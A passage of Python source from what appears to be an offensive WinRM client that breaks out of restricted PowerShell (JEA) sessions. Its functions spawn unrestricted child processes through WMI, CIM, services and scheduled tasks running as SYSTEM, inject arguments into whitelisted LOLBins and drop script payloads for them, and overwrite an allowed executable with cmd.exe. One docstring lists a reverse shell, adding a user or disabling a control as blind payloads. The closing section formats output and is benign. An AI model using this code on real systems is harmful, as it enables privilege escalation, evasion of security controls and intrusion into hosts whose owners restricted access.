    command: str, width: int, out_path: str, done_path: str,
    cleanup: typing.Optional[str] = None,
) -> str:
    """Full `powershell.exe -EncodedCommand ...` command line wrapping
    _child_capture_script -- used by the WMI/CIM/New-Service spawns (Start-Process
    passes the encoded inner script directly, see run_child_capture)."""
    return "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + _encode_ps(
        _child_capture_script(command, width, out_path, done_path, cleanup)
    )


def _self_delete_cmd(technique: str, resource: str) -> typing.Optional[str]:
    """The self-cleanup command a SYSTEM child runs to remove the artifact its
    spawn created (a service or a scheduled task), or None if the technique
    leaves nothing behind."""
    if technique in ("newservice", "cimservice", "wmiservice"):
        return '& "$env:SystemRoot\\System32\\sc.exe" delete ' + resource + " | Out-Null"
    if technique == "scheduledtask":
        return ('& "$env:SystemRoot\\System32\\schtasks.exe" /delete /tn '
                + resource + " /f | Out-Null")
    return None


def _service_create_script(technique: str, svc: str, pathname: str) -> str:
    """
    A scriptblock that creates a Win32_Service whose binary is `pathname` and
    starts it -- running the payload as **SYSTEM** (StartName=LocalSystem), a
    privilege escalation beyond the endpoint's run-as account. Two flavours:
    'cimservice' via Invoke-CimMethod, 'wmiservice' via Invoke-WmiMethod (whose
    ArgumentList must be in the alphabetical param order WMI expects).

    ServiceType/ErrorControl are uint8, hence the [byte] casts -- which need the
    language parser, so these work in Constrained/Full, not NoLanguage. Wrapped
    in `& { }`, so a hidden/Private Invoke-CimMethod/Invoke-WmiMethod still runs.
    """
    if technique == "cimservice":
        return (
            "& { Invoke-CimMethod -ClassName Win32_Service -MethodName Create -Arguments @{"
            "Name='" + svc + "';DisplayName='" + svc + "';PathName='" + pathname + "';"
            "ServiceType=[byte]16;ErrorControl=[byte]0;StartMode='Manual';"
            "DesktopInteract=$false;StartName='LocalSystem'} | Out-Null;"
            "Invoke-CimMethod -Query \"SELECT * FROM Win32_Service WHERE Name='" + svc
            + "'\" -MethodName StartService | Out-Null }"
        )
    # wmiservice: ArgumentList in WMI's alphabetical parameter order
    # (DesktopInteract, DisplayName, ErrorControl, LoadOrderGroup,
    #  LoadOrderGroupDependencies, Name, PathName, ServiceDependencies,
    #  ServiceType, StartMode, StartName, StartPassword).
    return (
        "& { Invoke-WmiMethod -Class Win32_Service -Name Create -ArgumentList "
        "@($false,'" + svc + "',[byte]0,$null,$null,'" + svc + "',('" + pathname
        + "'),$null,[byte]16,'Manual','LocalSystem',$null) | Out-Null;"
        "Start-Service -Name '" + svc + "' -ErrorAction SilentlyContinue }"
    )


def _scheduled_task_xml(child_cmdline_args: str) -> str:
    """
    A minimal Task Scheduler 1.2 XML that runs powershell.exe (with the given
    argument string) ONCE, as SYSTEM (S-1-5-18) at the highest run level. Passed
    as a plain string to `Register-ScheduledTask -Xml`, so the whole scheduled-
    task escape stays a *structured* cmdlet call -- usable even in NoLanguage,
    where a `New-ScheduledTaskAction | Register-ScheduledTask` pipeline (which
    needs object passing / expressions) would be rejected.
    """
    args = (child_cmdline_args.replace("&", "&amp;").replace("<", "&lt;")
            .replace(">", "&gt;"))
    return (
        "<?xml version=\"1.0\" encoding=\"UTF-16\"?>"
        "<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">"
        "<Principals><Principal id=\"Author\"><UserId>S-1-5-18</UserId>"
        "<RunLevel>HighestAvailable</RunLevel></Principal></Principals>"
        "<Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>"
        "<AllowHardTerminate>true</AllowHardTerminate>"
        "<StartWhenAvailable>true</StartWhenAvailable><Enabled>true</Enabled>"
        "<ExecutionTimeLimit>PT1H</ExecutionTimeLimit></Settings>"
        "<Actions Context=\"Author\"><Exec><Command>powershell.exe</Command>"
        "<Arguments>" + args + "</Arguments></Exec></Actions></Task>"
    )


def _spawn_via(
    r_pool: RunspacePool,
    technique: str,
    cmdline: str,
    b64: str,
    resource: typing.Optional[str] = None,
    exe: typing.Optional[str] = None,
) -> "PowerShell":
    """
    Spawns a child process via a structured cmdlet call (add_cmdlet/add_parameter),
    which works even in NoLanguage -- unlike add_script. `technique` selects the
    primitive; returns the invoked PowerShell so the caller can check had_errors.
    For 'newservice'/'scheduledtask', `resource` is the service/task name (also
    baked into the child payload for self-cleanup). For 'externalcmd', `exe` is
    the VisibleExternalCommand shell to launch the child through.
    """
    if technique == "externalcmd":
        # Invoke an allowed external shell to launch our powershell child. External
        # commands are NOT gated by the session LanguageMode, so this escapes even
        # NoLanguage when a shell exe is in VisibleExternalCommands.
        shell = exe or "cmd.exe"
        base = shell.rsplit("\\", 1)[-1].lower()
        ps = PowerShell(r_pool)
        if base in ("powershell.exe", "pwsh.exe"):
            (ps.add_cmdlet(shell)
               .add_argument("-NoProfile").add_argument("-NonInteractive")
               .add_argument("-EncodedCommand").add_argument(b64))
        else:  # cmd.exe (or anything cmd-like): wrap a powershell child
            ps.add_cmdlet(shell).add_argument("/c").add_argument(cmdline)
        ps.invoke()
        return ps

    if technique == "newservice":
        # Create a service whose binary IS our payload, then ask SCM to start it:
        # the binary runs as SYSTEM (privilege escalation), fails the service
        # control handshake (1053) AFTER our code has already run, and deletes
        # its own service. Two structured invokes, both NoLanguage-safe.
        ps = PowerShell(r_pool)
        (ps.add_cmdlet("New-Service")
           .add_parameter("Name", resource)
           .add_parameter("BinaryPathName", cmdline))
        ps.invoke()
        if ps.had_errors:
            return ps
        starter = PowerShell(r_pool)
        (starter.add_cmdlet("Start-Service")
                .add_parameter("Name", resource)
                .add_parameter("ErrorAction", "SilentlyContinue"))
        try:
            starter.invoke()
        except (WSManFaultError, WinRMTransportError):
            pass  # 1053 timeout is expected; the payload already ran.
        return ps

    if technique == "scheduledtask":
        # Register a one-shot task (as SYSTEM, via -Xml so it's a pure structured
        # string arg -> NoLanguage-safe) whose action is our powershell child,
        # then start it. The child runs as SYSTEM, captures output, and deletes
        # its own task. Register-ScheduledTask -Xml takes the action inline, so we
        # never have to pass a live object between structured calls.
        xml = _scheduled_task_xml(
            "-NoProfile -NonInteractive -EncodedCommand " + b64
        )
        ps = PowerShell(r_pool)
        (ps.add_cmdlet("Register-ScheduledTask")
           .add_parameter("TaskName", resource)
           .add_parameter("Xml", xml)
           .add_parameter("Force", True))
        ps.invoke()
        if ps.had_errors:
            return ps
        starter = PowerShell(r_pool)
        (starter.add_cmdlet("Start-ScheduledTask").add_parameter("TaskName", resource))
        try:
            starter.invoke()
        except (WSManFaultError, WinRMTransportError):
            pass
        return ps

    if technique in ("cimservice", "wmiservice"):
        # Create + start a Win32_Service (as SYSTEM) via CIM/WMI, in one
        # scriptblock (the uint8 [byte] casts need the parser). The child runs as
        # SYSTEM, captures output, and deletes its own service.
        ps = PowerShell(r_pool)
        ps.add_script(_service_create_script(technique, resource, cmdline))
        ps.invoke()
        return ps

    if technique == "lolbin":
        # Argument-injection into a whitelisted LOLBin (wmic/scriptrunner/wt): the
        # external command is allowed, and JEA doesn't restrict its arguments, so
        # we inject args that make it spawn our child. Structured (add_argument),
        # so no shell-quoting hazard -- works even in NoLanguage.
        exe_name = (exe or "wmic.exe").rsplit("\\", 1)[-1].lower()
        builder = _LOLBIN_ARGS.get(exe_name, _LOLBIN_ARGS["wmic.exe"])
        ps = PowerShell(r_pool)
        ps.add_cmdlet(exe or "wmic.exe")
        for arg in builder(cmdline):
            ps.add_argument(arg)
        ps.invoke()
        return ps

    ps = PowerShell(r_pool)
    if technique == "wmi":
        (ps.add_cmdlet("Invoke-WmiMethod")
           .add_parameter("Class", "Win32_Process")
           .add_parameter("Name", "Create")
           .add_parameter("ArgumentList", cmdline))
    elif technique == "cim":
        (ps.add_cmdlet("Invoke-CimMethod")
           .add_parameter("ClassName", "Win32_Process")
           .add_parameter("MethodName", "Create")
           .add_parameter("Arguments", {"CommandLine": cmdline}))
    elif technique == "startprocess":
        (ps.add_cmdlet("Start-Process")
           .add_parameter("FilePath", "powershell.exe")
           .add_parameter("ArgumentList",
                          ["-NoProfile", "-NonInteractive", "-EncodedCommand", b64])
           .add_parameter("WindowStyle", "Hidden"))
    else:
        raise ValueError("unknown spawn technique: %s" % technique)
    ps.invoke()
    return ps


def _read_one(r_pool: RunspacePool, path: str, use_sb: bool) -> typing.Optional[str]:
    """Read one file with -Raw and return its text (or None on error/empty).
    `use_sb` routes via a scriptblock so a hidden/Private Get-Content still runs."""
    r = PowerShell(r_pool)
    if use_sb:
        r.add_script("& { Get-Content -LiteralPath '" + path
                     + "' -Raw -ErrorAction SilentlyContinue }")
    else:
        (r.add_cmdlet("Get-Content").add_parameter("LiteralPath", path)
           .add_parameter("Raw", True).add_parameter("ErrorAction", "SilentlyContinue"))
    try:
        r.invoke()
    except Exception:
        return None
    return _obj_text(r.output[0]) if r.output else ""


def _poll_count(r_pool: RunspacePool, done_path: str, use_sb: bool = False) -> int:
    """
    Poll the done marker (bounded ~30 s) until the child has written the number of
    output chunks it produced. Returns that count, or -1 on timeout. Never raises.
    """
    for _ in range(150):  # ~30s
        v = _read_one(r_pool, done_path, use_sb)
        if v is None:
            return -1
        v = v.strip()
        if v.isdigit():
            return int(v)
        time.sleep(0.2)
    return -1


def _read_chunks(
    r_pool: RunspacePool, out_base: str, count: int, use_sb: bool = False
) -> None:
    """
    Read the child's FULL output back one <out_base>_c<i>.txt chunk at a time and
    emit it line by line. Each chunk is <= _READ_CHUNK chars, so no single WSMan
    response is big enough to hang / BadMIC the NTLM-sealed channel -- and nothing
    is dropped. Never raises: a failed chunk is reported and reading continues.
    """
    buf = []
    for i in range(max(0, count)):
        text = _read_one(r_pool, "{}_c{}.txt".format(out_base, i), use_sb)
        if text is None:
            ui.err("Output chunk {}/{} failed to transfer -- result may be partial."
                   .format(i + 1, count))
            break
        buf.append(text)
    for line in "".join(buf).splitlines():
        _emit_line(line)


def _remove_paths(r_pool: RunspacePool, paths, use_sb: bool = False) -> None:
    """Best-effort deletion of `paths` (ignore failures). Routed via a scriptblock
    when use_sb so a hidden/Private Remove-Item still runs."""
    paths = [p for p in paths if p]
    if not paths:
        return
    try:
        c = PowerShell(r_pool)
        if use_sb:
            quoted = ",".join("'" + p + "'" for p in paths)
            c.add_script("& { Remove-Item -LiteralPath " + quoted
                         + " -Force -ErrorAction SilentlyContinue }")
        else:
            (c.add_cmdlet("Remove-Item").add_parameter("LiteralPath", list(paths))
               .add_parameter("Force", True).add_parameter("ErrorAction", "SilentlyContinue"))
        c.invoke()
    except (WSManFaultError, WinRMTransportError):
        pass


def _cleanup_capture(
    r_pool: RunspacePool, out_base: str, done_path: str, count: int, use_sb: bool = False
) -> None:
    """Best-effort removal of the chunk files + done marker (ignore failures)."""
    paths = ["{}_c{}.txt".format(out_base, i) for i in range(max(0, count))] + [done_path]
    _remove_paths(r_pool, paths, use_sb)


def run_child_capture(
    r_pool: RunspacePool, command: str, width: int, technique: str = "wmi",
    shell: typing.Optional[str] = None,
) -> bool:
    """
    Runs `command` in a child powershell.exe spawned via a *structured* cmdlet
    call (WMI/CIM Win32_Process Create, New-Service, Start-Process, a scheduled
    task, or a VisibleExternalCommand shell) and CAPTURES its output through a
    temp file -- an escape that works under ConstrainedLanguage AND NoLanguage
    (WMI/CIM/New-Service/ScheduledTask/externalcmd), because every step is a
    single structured cmdlet call (not a script the restricted parser rejects).
    The child starts in FullLanguage, so `command` runs unconstrained, writes its
    output to a temp file, and we read it back.

    The spawn is async, so we poll for a 'done' marker before reading. Both the
    poll and the read go through _obj_text(), because a real JEA Get-Content
    returns provider-decorated line objects whose str() is 'None' -- reading them
    naively is why an early build showed "None" instead of the captured output.
    Returns success.
    """
    out_path, done_path = _temp_pair()
    _svc_techs = ("newservice", "scheduledtask", "cimservice", "wmiservice")
    resource = "dwr" + _rand_token() if technique in _svc_techs else None
    cleanup = _self_delete_cmd(technique, resource) if resource else None
    b64 = _encode_ps(_child_capture_script(command, width, out_path, done_path, cleanup))
    cmdline = "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + b64
    if technique in ("newservice", "cimservice", "wmiservice"):
        # A service binary that IS powershell.exe won't run its -EncodedCommand
        # (SCM/service context swallows it); wrapping in `cmd /c` makes cmd.exe
        # the service binary and powershell a normal child, which captures fine.
        cmdline = "cmd.exe /c " + cmdline
    spawn = _spawn_via(r_pool, technique, cmdline, b64, resource=resource, exe=shell)
    if spawn.had_errors:
        for err in spawn.streams.error:
            ui.err(str(err._to_string))
        return False

    # Poll for the chunk count, read+emit every chunk (FULL output, bounded
    # transfers), then clean up. All bounded and non-raising -- no hang, no drop.
    count = _poll_count(r_pool, done_path, use_sb=False)
    if count < 0:
        ui.warn("Child did not signal completion in time -- output may be partial.")
    _read_chunks(r_pool, out_path, count, use_sb=False)
    _cleanup_capture(r_pool, out_path, done_path, count, use_sb=False)
    return True


def _funcwrap_spawn(cmdline: str) -> str:
    """Scriptblock-wrapped WMI Win32_Process Create. Because the call is inside
    `& { }`, a JEA-hidden (Private) Invoke-WmiMethod still resolves and runs --
    the visibility restriction only blocks *top-level* name resolution. Needs the
    parser, so ConstrainedLanguage/FullLanguage only (NoLanguage rejects it)."""
    return ("$null = & { Invoke-WmiMethod -Class Win32_Process -Name Create "
            "-ArgumentList '" + cmdline + "' }")


def run_funcwrap_capture(r_pool: RunspacePool, command: str, width: int) -> bool:
    """
    Capture `command`'s output by spawning the child through a *scriptblock-
    wrapped* Invoke-WmiMethod, which bypasses JEA command VISIBILITY: even if
    Invoke-WmiMethod (and Get-Content/Remove-Item) are hidden by the role's
    VisibleCmdlets allowlist, they still run inside `& { }`. Every step is sent
    as a small scriptblock via add_script, so this needs the language parser --
    it works in ConstrainedLanguage and FullLanguage, but NOT NoLanguage.

    Verified against a real endpoint where Invoke-WmiMethod was NOT visible: the
    scriptblock form ran the hidden cmdlet and captured the child's output.
    """
    out_path, done_path = _temp_pair()
    b64 = _encode_ps(_child_capture_script(command, width, out_path, done_path))
    cmdline = "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + b64

    spawn = PowerShell(r_pool)
    spawn.add_script(_funcwrap_spawn(cmdline))
    spawn.invoke()
    if spawn.had_errors:
        for err in spawn.streams.error:
            ui.err(str(err._to_string))
        return False

    # Poll + read via scriptblocks (use_sb=True) so hidden Get-Content still runs;
    # chunked, bounded and non-raising, so a large/slow command can't hang.
    count = _poll_count(r_pool, done_path, use_sb=True)
    if count < 0:
        ui.warn("Child did not signal completion in time -- output may be partial.")
    _read_chunks(r_pool, out_path, count, use_sb=True)
    _cleanup_capture(r_pool, out_path, done_path, count, use_sb=True)
    return True


def run_copyitem_capture(
    r_pool: RunspacePool, command: str, width: int,
    target: typing.Optional[str] = None,
) -> bool:
    """
    Turn a whitelisted NON-shell VisibleExternalCommand into a shell by
    overwriting its on-disk binary with cmd.exe (the JEA run-as account is a
    local admin, so it can write the file), then run `command` through that now-
    weaponised allowed command via `externalcmd`. Escapes a role whose only
    external command is something harmless like a custom tool.

    `target` is the WRITABLE exe path to clobber (from compute_bypass_info, which
    already skips %SystemRoot%/WRP-protected candidates); if omitted it's resolved
    here. Destructive on the chosen exe -- the path is reported before it's clobbered.
    """
    if not target:
        target = _pick_writable_copyitem(_enum_app_paths(r_pool))
    if not target:
        ui.err("copyitem: no WRITABLE non-shell allowed exe to overwrite "
               "(all candidates are under %SystemRoot%, protected by WRP).")
        return False
    ui.warn("copyitem OVERWRITES {} with cmd.exe (destructive).".format(target))
    c = PowerShell(r_pool)
    safe_target = target.replace("'", "''")
    c.add_script("& { Copy-Item -LiteralPath \"$env:SystemRoot\\System32\\cmd.exe\" "
                 "-Destination '" + safe_target + "' -Force }")
    try:
        c.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err("copyitem: copy failed: {}".format(e))
        return False
    if c.had_errors:
        for e in c.streams.error:
            ui.err(str(e._to_string))
        return False
    # The allowed path now IS cmd.exe -> drive it (by full path) like any shell.
    return run_child_capture(r_pool, command, width, "externalcmd", shell=target)


def run_lolbin_file_capture(
    r_pool: RunspacePool, command: str, width: int, exe: str,
) -> bool:
    """
    Capture `command` via a FILE-PAYLOAD LOLBin (cscript/wscript/mshta/regsvr32/
    msbuild). These can't take a command inline, but they RUN a script/project
    FILE, so we drop a tiny payload that launches our standard capture child,
    point the whitelisted LOLBin at it, and read the chunked output back.

    The payload is written with a scriptblock-wrapped Set-Content (so it works
    even when Set-Content is hidden by the role), which needs the parser ->
    ConstrainedLanguage/FullLanguage. In NoLanguage the argument-injection LOLBins
    and WMI/CIM cover the same ground. All five payload flavours were validated
    locally under redirected handles (the JEA/PSRP capture condition). Best-effort
    cleanup removes the payload file as well as the output chunks.
    """
    base = exe.rsplit("\\", 1)[-1].lower()
    spec = _LOLBIN_FILES.get(base)
    if not spec:
        ui.err("lolbin: {} is not a known file-payload LOLBin.".format(base))
        return False
    ext, payload_fn, invoke_fn = spec

    out_path, done_path = _temp_pair()
    b64 = _encode_ps(_child_capture_script(command, width, out_path, done_path))
    cmdline = "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + b64
    payload_path = "C:\\Windows\\Temp\\dwr_{}{}".format(_rand_token(), ext)
    payload = payload_fn(cmdline)

    # Drop the payload via a scriptblock so a hidden/Private Set-Content still runs.
    # Payloads use only double-quotes; still escape ' for the PS single-quoted value.
    w = PowerShell(r_pool)
    w.add_script("& { Set-Content -LiteralPath '" + payload_path
                 + "' -Value '" + payload.replace("'", "''")
                 + "' -Encoding ascii -Force }")
    try:
        w.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err("lolbin: could not write the {} payload: {}".format(ext, e))
        return False
    if w.had_errors:
        for e in w.streams.error:
            ui.err(str(e._to_string))
        return False

    # Point the whitelisted LOLBin at the payload (structured -> no quoting hazard).
    spawn = PowerShell(r_pool)
    spawn.add_cmdlet(exe)
    for arg in invoke_fn(payload_path):
        spawn.add_argument(arg)
    try:
        spawn.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err("lolbin: {} failed: {}".format(base, e))
        _remove_paths(r_pool, [payload_path], use_sb=True)
        return False
    if spawn.had_errors:
        for e in spawn.streams.error:
            ui.err(str(e._to_string))

    count = _poll_count(r_pool, done_path, use_sb=True)
    if count < 0:
        ui.warn("Child did not signal completion in time -- output may be partial.")
    _read_chunks(r_pool, out_path, count, use_sb=True)
    _cleanup_capture(r_pool, out_path, done_path, count, use_sb=True)
    _remove_paths(r_pool, [payload_path], use_sb=True)
    return True


def run_blind(
    r_pool: RunspacePool, command: str, technique: str,
    shell: typing.Optional[str] = None,
) -> None:
    """
    Fire-and-forget execution of `command` on the target with NO output capture,
    via a single structured spawn (works in NoLanguage). For payloads where you
    don't need stdout: a reverse shell, add-a-user, disable a control, etc.
    """
    resource = None
    if technique in ("newservice", "scheduledtask", "cimservice", "wmiservice"):
        # The service/task must clean itself up (the parent may have no way to
        # delete one): bake the self-delete into the SYSTEM child's payload.
        resource = "dwr" + _rand_token()
        payload = (
            "$ProgressPreference='SilentlyContinue';try{ & { " + command + " } }"
            "finally{ " + _self_delete_cmd(technique, resource) + " }"
        )
    else:
        payload = "$ProgressPreference='SilentlyContinue';" + command
    b64 = _encode_ps(payload)
    cmdline = "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + b64
    if technique in ("newservice", "cimservice", "wmiservice"):
        cmdline = "cmd.exe /c " + cmdline  # see run_child_capture: service binary must be cmd
    try:
        if technique == "funcwrap":
            # Scriptblock-wrapped spawn -> bypasses visibility of Invoke-WmiMethod.
            ps = PowerShell(r_pool)
            ps.add_script(_funcwrap_spawn(cmdline))
            ps.invoke()
        else:
            ps = _spawn_via(r_pool, technique, cmdline, b64, resource=resource, exe=shell)
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err("Blind spawn failed: {}".format(e))
        return
    except Exception as e:
        log.error("Blind spawn '%s' error: %s", technique, e, exc_info=True)
        ui.err("Blind spawn errored: {}".format(e))
        return
    if ps.had_errors:
        for err in ps.streams.error:
            ui.err(str(err._to_string))
        return
    ui.line(
        "ok",
        "Launched on the target via ",
        (technique, "val.cmd"),
        " (blind -- no output captured).",
    )


def _extract_method(tokens: list) -> typing.Tuple[typing.Optional[str], str]:
    """
    Pulls an optional `-m <name>` / `--method <name>` out of a command's tokens
    (the advanced 'choose the jailbreak method' switch), returning
    (method_or_None, remaining_command_string).
    """
    method = None
    rest = []
    i = 0
    while i < len(tokens):
        if tokens[i] in ("-m", "--method") and i + 1 < len(tokens):
            method = tokens[i + 1].lower()
            i += 2
        else:
            rest.append(tokens[i])
            i += 1
    return method, " ".join(rest)


def run_jailbreak_technique(
    r_pool: RunspacePool, technique: str, command: str, width: int,
    shell: typing.Optional[str] = None,
) -> bool:
    """
    Runs `command` (capturing output) via a named jailbreak technique.

    Returns True on success. Never raises: a technique that blows up (blocked
    cmdlet, transport error, unexpected server behaviour) is reported and the
    operator is nudged to try another method, so one bad bypass can't wedge the
    session.
    """
    ui.info("runjail via '{}'...".format(technique))
    try:
        if technique == "process":
            _run_and_stream(r_pool, build_dotnet_exec_script(command, width))
            return True
        elif technique == "funcwrap":
            ui.hint("Bypassing command visibility via a scriptblock (calls the hidden cmdlet).")
            return run_funcwrap_capture(r_pool, command, width)
        elif technique == "copyitem":
            # `shell` carries the writable target path resolved by the caller.
            return run_copyitem_capture(r_pool, command, width, target=shell)
        elif technique in ("startprocess", "wmi", "cim", "newservice", "scheduledtask",
                           "cimservice", "wmiservice", "externalcmd", "lolbin"):
            if technique in ("newservice", "scheduledtask", "cimservice", "wmiservice"):
                ui.hint("This escape runs as SYSTEM (privilege escalation).")
            if technique == "lolbin":
                lb = (shell or "wmic.exe").rsplit("\\", 1)[-1].lower()
                if lb in _LOLBIN_FILES:
                    ui.hint("Dropping a script payload for the allowed LOLBin '{}'.".format(lb))
                    return run_lolbin_file_capture(r_pool, command, width, shell or lb)
                ui.hint("Argument-injection into the allowed LOLBin '{}'.".format(shell or "wmic.exe"))
            return run_child_capture(r_pool, command, width, technique, shell=shell)
        else:
            ui.err(
                "Technique '{}' cannot capture output; use runblind.".format(technique)
            )
            return False
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err("Technique '{}' failed: {}".format(technique, e))
        ui.hint("Try another method: runjail -m <method> ...  (see 'jailbreak')")
        return False
    except Exception as e:
        log.error("runjail technique '%s' error: %s", technique, e, exc_info=True)
        ui.err("Technique '{}' errored: {}".format(technique, e))
        ui.hint("Try another method: runjail -m <method> ...  (see 'jailbreak')")
        return False


# Name of the global variable (inside the remote PowerShell process) that
# holds the unrestricted nested Runspace created by ensure_unrestricted_runspace().
_UNRESTRICTED_RUNSPACE_VAR = "$Global:__EvilWinrmUnrestrictedRunspace"


def _ps_dotnet_literal(value: typing.Any) -> str:
    """
    Renders a Python value as a PowerShell literal safe to embed in a script
    that runs in a (possibly restricted) session. Strings are round-tripped
    through base64/UTF-16LE so no quoting/escaping of the value is needed on
    the wire; ints/bools/lists are emitted natively.
    """
    if isinstance(value, bool):
        return "$true" if value else "$false"
    if isinstance(value, int):
        return str(value)
    if isinstance(value, (list, tuple)):
        return "@(" + ",".join(_ps_dotnet_literal(v) for v in value) + ")"
    b64 = base64.b64encode(str(value).encode("utf-16-le")).decode("ascii")
    return f"([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64}')))"


def build_unrestricted_wrapper(
    script: str,
    parameters: typing.Optional[dict] = None,
    format_output: bool = False,
    emit_errors: bool = False,
    out_width: int = 512,
) -> str:
    """
    Wraps `script` (+ optional parameters) so it executes inside the nested,
    unrestricted Runspace created by ensure_unrestricted_runspace(), instead
    of the JEA-restricted RunspacePool the wrapper itself is sent to. This is
    what lets features that depend on cmdlets hidden by a JEA role capability
    (file transfer, Import-Module, reflection, ...) work again after a
    successful `unrestrict`.

    The wrapper is built from raw .NET only (it runs in the restricted outer
    context, where named cmdlets may all be hidden), and:
      - re-emits the nested pipeline's output objects as its own output;
      - if format_output, pipes them through the nested runspace's own
        Out-String first, so the client sees the exact native formatting
        (tables/lists) PowerShell would render;
      - if emit_errors, re-emits nested error records as "[!] ..." output
        lines (used by display-oriented callers; JSON-protocol callers keep
        this off and rely on their own in-script error reporting).
    """
    b64 = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    lines = [
        f"$__src=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64}'))",
        "$__ps=[PowerShell]::Create()",
        f"$__ps.Runspace={_UNRESTRICTED_RUNSPACE_VAR}",
        "$null=$__ps.AddScript($__src)",
    ]
    for name, value in (parameters or {}).items():
        lines.append(f"$null=$__ps.AddParameter('{name}',{_ps_dotnet_literal(value)})")
    if format_output:
        lines.append("$null=$__ps.AddCommand('Out-String')")
        lines.append(f"$null=$__ps.AddParameter('Width',{out_width})")
    invoke = "try{$__ps.Invoke()}finally{"
    if emit_errors:
        invoke += 'foreach($__e in $__ps.Streams.Error){"[!] $__e"};'
    invoke += "$__ps.Dispose()}"
    lines.append(invoke)
    return ";".join(lines)


def build_unrestricted_wrapper_outstring(command: str, width: int = 120) -> str:
    """
    Runs `command` inside the persistent unrestricted nested Runspace (see
    ensure_unrestricted_runspace()) piped through `Out-String -Stream`, and
    re-emits the resulting lines. This is the EXACT rendering a normal (non-JEA)
    session uses (`command | Out-String -Stream`) -- same cmdlet, same
    host-independent formatting -- so unrestricted output is identical to a full
    session for ANY command (`cat`, `ls`, `ps`, pipelines, loaded functions...).

    It deliberately replaces the old serialize -> child-process -> deserialize
    path, whose CLIXML round-trip mangled output (e.g. Get-Content lines came
    back decorated with ETS note properties and rendered as a property table
    instead of the file's text). `cd`, variables and loadps-loaded functions
    still persist across commands because the nested Runspace is reused. Nested
    error records are re-emitted as `[!] ...` lines for red client-side display.
    """
    b64 = base64.b64encode(command.encode("utf-16-le")).decode("ascii")
    lines = [
        f"$__src=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64}'))",
        "$__ps=[PowerShell]::Create()",
        f"$__ps.Runspace={_UNRESTRICTED_RUNSPACE_VAR}",
        "$null=$__ps.AddScript($__src)",
        "$null=$__ps.AddCommand('Out-String')",
        "$null=$__ps.AddParameter('Stream',$true)",
        f"$null=$__ps.AddParameter('Width',{width})",
        # Safety cap at the source: Select-Object -First stops the upstream after N
        # lines, so an unbounded result (e.g. `gci C:\ -Recurse`) can't stream MBs
        # over the NTLM-sealed channel (which hangs / fails a message-integrity check).
        "$null=$__ps.AddCommand('Select-Object')",
        f"$null=$__ps.AddParameter('First',{_CAPTURE_LINES})",
        "try{$__ps.Invoke()}finally{"
        'foreach($__e in $__ps.Streams.Error){"[!] $__e"};'
        "$__ps.Dispose()}",
    ]
    return ";".join(lines)


# Curated "default views" for the client-side fallback renderer (used only
# when the endpoint hides Out-String). Each entry maps a .NET type suffix to
# the small set of columns PowerShell's own format.ps1xml shows for it, so a
# plain `ls`/`ps` doesn't dump every single property. Matched by type-name
# suffix because deserialized objects are tagged e.g. "Deserialized.System.IO.FileInfo".
_DEFAULT_VIEWS = (
    ("System.IO.DirectoryInfo", ("Mode", "LastWriteTime", "Length", "Name")),
    ("System.IO.FileInfo", ("Mode", "LastWriteTime", "Length", "Name")),
    ("System.Diagnostics.Process", ("Id", "Handles", "CPU", "ProcessName")),
    (
        "System.ServiceProcess.ServiceController",
        ("Status", "Name", "DisplayName"),
    ),
    ("System.Management.Automation.PathInfo", ("Path",)),
)

# Matches a CLIXML DateTime's text form, e.g. "2021-05-08T01:14:19.8141349-07:00".
# pypsrp's "DT" deserializer never turns these into a Python datetime -- it
# just returns the raw XML text (see pypsrp.serializer) -- so LastWriteTime
# etc. would otherwise print with full 100ns-tick precision and a UTC offset
# instead of PowerShell's familiar short form.
_DT_RE = re.compile(
    r"^(?P<y>\d{4})-(?P<mo>\d{2})-(?P<d>\d{2})T"
    r"(?P<h>\d{2}):(?P<mi>\d{2}):\d{2}(?:\.\d+)?"
    r"(?:Z|[+-]\d{2}:\d{2})?$"
)


def _format_ps_datetime(text: str) -> typing.Optional[str]:
    """
    Reformats a CLIXML DateTime string into PowerShell's short display form
    (e.g. "5/8/2021  1:14 AM"), matching what Format-Table shows for
    LastWriteTime/CreationTime/etc. Returns None if `text` isn't one.
    """
    m = _DT_RE.match(text)
    if not m:
        return None
    hour = int(m["h"])
    hour12 = hour % 12 or 12
    ampm = "AM" if hour < 12 else "PM"
    return f"{int(m['mo'])}/{int(m['d'])}/{m['y']}  {hour12}:{m['mi']} {ampm}"


def _is_blank_value(value: typing.Any) -> bool:
    """
    True for PowerShell $null, and for a depth-truncated nested complex
    property (e.g. PathInfo.Drive when serialized for remoting): pypsrp still
    hands back a live GenericComplexObject for these, not Python None, but it
    carries no adapted/extended properties and no ToString, and stringifying
    it falls back to the literal text "None" (pypsrp._utils.to_unicode(None)
    == str(None)) -- which is useless to show a user.
    """
    if value is None:
        return True
    if isinstance(value, (str, int, float, bool)):
        return False
    adapted = getattr(value, "adapted_properties", None)
    extended = getattr(value, "extended_properties", None)
    return not adapted and not extended and getattr(value, "to_string", "") is None


def _ps_display_value(value: typing.Any) -> str:
    """Renders a single property's value for client-side table/list display."""
    if _is_blank_value(value):
        return ""
    if isinstance(value, str):
        return _format_ps_datetime(value) or value
    return str(value)


def _display_props(obj: typing.Any) -> typing.Tuple[typing.Optional[list], typing.Optional[dict]]:
    """
    Returns (type_names, merged_props) for a complex PSRP object, or
    (None, None) for primitives/empties. Adapted and extended properties are
    merged (extended -- e.g. the FileSystem provider's 'Mode' -- take
    precedence) so the fallback renderer can reproduce PowerShell's default
    columns even for properties that aren't part of the raw .NET adapter.
    """
    if isinstance(obj, (str, int, float, bool)) or obj is None:
        return None, None
    adapted = getattr(obj, "adapted_properties", None) or {}
    extended = getattr(obj, "extended_properties", None) or {}
    if not adapted and not extended:
        return None, None
    merged = dict(adapted)
